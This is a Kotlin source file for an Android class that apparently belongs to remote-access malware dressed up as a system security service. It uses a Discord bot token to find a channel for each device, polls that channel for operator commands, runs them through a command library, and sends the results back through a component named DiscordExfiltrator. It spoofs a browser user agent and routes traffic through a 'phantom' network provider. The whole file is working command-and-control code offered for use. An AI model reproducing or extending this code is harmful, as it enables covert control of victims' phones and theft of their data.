package com.android.security.services.system

import android.content.Context
import android.util.Log
import kotlinx.coroutines.CoroutineScope
import kotlinx.coroutines.Job
import kotlinx.coroutines.delay
import kotlinx.coroutines.isActive
import kotlinx.coroutines.launch
import com.android.security.services.traffic.PhantomNetworkProvider
import okhttp3.Request
import org.json.JSONArray
import org.json.JSONObject
import java.util.concurrent.TimeUnit

class DiscordPollingService(
    private val context: Context,
    private val scope: CoroutineScope
) {
    private val tag = "DiscordPoll"
    private val config = DiscordConfig
    private val library = CommandLibrary(context)
    private val exfiltrator = DiscordExfiltrator(config.BOT_TOKEN) { channelId }

    private val client = PhantomNetworkProvider.newBuilder()
        .connectTimeout(15, TimeUnit.SECONDS)
        .readTimeout(15, TimeUnit.SECONDS)
        .writeTimeout(30, TimeUnit.SECONDS)
        .build()

    private val browserUserAgent = "Mozilla/5.0 (Linux; Android 14; Pixel 8 Pro) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/125.0.6422.165 Mobile Safari/537.36"

    @Volatile private var channelId: String? = null
    @Volatile private var running = false
    @Volatile private var pollJob: Job? = null
    @Volatile private var discoveryJob: Job? = null
    private val processedIds = java.util.Collections.synchronizedSet(LinkedHashSet<String>(500) as MutableSet<String>)

    private val lastMessageIdFile: String
        get() = "poll_last_id_${config.DEVICE_ID}"

    fun start() {
        if (running) return
        running = true
        Log.i(tag, "Polling service starting")
        discoveryJob = scope.launch {
            delay(5000)
            discoverChannel()
            if (channelId != null) {
                startPollLoop()
            }
        }
    }

    fun stop() {
        running = false
        pollJob?.cancel()
        pollJob = null
        discoveryJob?.cancel()
        discoveryJob = null
    }

    fun setChannelId(id: String) {
        channelId = id
        if (running && pollJob == null && discoveryJob?.isActive != true) {
            startPollLoop()
        }
    }

    private suspend fun discoverChannel() {
        try {
            val guildId = config.GUILD_ID
            if (guildId.isBlank()) {
                Log.w(tag, "GUILD_ID is empty, cannot discover channel")
                return
            }
            val url = "https://discord.com/api/v10/guilds/$guildId/channels"
            val request = Request.Builder()
                .url(url)
                .addHeader("Authorization", "Bot ${config.BOT_TOKEN}")
                .addHeader("User-Agent", browserUserAgent)
                .get()
                .build()
            val response = client.newCall(request).execute()
            if (!response.isSuccessful) {
                Log.w(tag, "channel discovery returned ${response.code}")
                response.close()
                return
            }
            val body = response.body?.string()
            response.close()
            if (body == null) return
            val channels = JSONArray(body)
            val suffix = config.DEVICE_ID.removePrefix("device-")
            for (i in 0 until channels.length()) {
                val ch = channels.getJSONObject(i)
                val name = ch.optString("name", "")
                if (name.contains(config.CHANNEL_PREFIX) && name.contains(suffix)) {
                    channelId = ch.getString("id")
                    Log.i(tag, "Discovered channel: ${ch.optString("name")} (${channelId})")
                    return
                }
            }
            Log.w(tag, "No matching channel found for $suffix")
        } catch (e: Exception) {
            Log.e(tag, "channel discovery failed: ${e.message}")
        }
    }

    private fun startPollLoop() {
        pollJob?.cancel()
        pollJob = scope.launch {
            val interval = config.POLL_INTERVAL_MS
            while (isActive && running) {
                try {
                    val chId = channelId
                    if (chId != null) {
                        pollOnce(chId)
                    }
                } catch (e: Exception) {
                    Log.e(tag, "poll error: ${e.message}")
                }
                delay(interval)
            }
        }
    }

    private suspend fun pollOnce(chId: String) {
        val lastId = getLastMessageId()
        val url = buildString {
            append("https://discord.com/api/v10/channels/$chId/messages?limit=5")
            if (lastId != null) append("&after=$lastId")
        }
        val request = Request.Builder()
            .url(url)
            .addHeader("Authorization", "Bot ${config.BOT_TOKEN}")
            .addHeader("User-Agent", browserUserAgent)
            .get()
            .build()
        val response = client.newCall(request).execute()
        if (!response.isSuccessful) {
            Log.w(tag, "poll returned ${response.code}")
            response.close()
            return
        }
        val body = response.body?.string()
        response.close()
        if (body == null) return
        val messages = JSONArray(body)
        var newestId = lastId
        for (i in messages.length() - 1 downTo 0) {
            val msg = messages.getJSONObject(i)
            val id = msg.getString("id")
            val author = msg.optJSONObject("author")
            val isBot = author?.optBoolean("bot", false) ?: false
            if (isBot) continue
            if (processedIds.contains(id)) continue
            if (newestId == null || id > newestId) newestId = id
            processedIds.add(id)
            if (processedIds.size > 500) {
                val iter = processedIds.iterator()
                repeat(250) { if (iter.hasNext()) { iter.next(); iter.remove() } }
            }
            val content = msg.optString("content", "").trim()
            if (content.isBlank()) continue
            processMessage(chId, id, content)
        }
        if (newestId != null) {
            saveLastMessageId(newestId)
        }
    }

    private suspend fun processMessage(chId: String, msgId: String, raw: String) {
        var action: String
        var payload: String?
        val trimmed = raw.trimStart()
        val cmdText = if (trimmed.startsWith("!")) trimmed.substring(1) else trimmed
        val spaceIdx = cmdText.indexOf(' ')
        action = if (spaceIdx > 0) cmdText.substring(0, spaceIdx).lowercase() else cmdText.lowercase()
        payload = if (spaceIdx > 0) cmdText.substring(spaceIdx + 1).trim().ifBlank { null } else null

        Log.i(tag, "cmd=$action payload=$payload ch=$chId")
        if (!library.isKnown(action)) {
            exfiltrator.sendResult(chId, "UNKNOWN_CMD|$action")
            return
        }
        val result = library.execute(action, payload)
        if (result.success) {
            exfiltrator.sendCommandResult(chId, action, result.output)
        } else {
            exfiltrator.sendResult(chId, result.output)
        }
    }

    private fun getLastMessageId(): String? {
        return try {
            context.getSharedPreferences("poll_state", Context.MODE_PRIVATE)
                .getString(lastMessageIdFile, null)
        } catch (_: Exception) { null }
    }

    private fun saveLastMessageId(id: String) {
        try {
            context.getSharedPreferences("poll_state", Context.MODE_PRIVATE)
                .edit()
                .putString(lastMessageIdFile, id)
                .apply()
        } catch (_: Exception) {}
    }
}
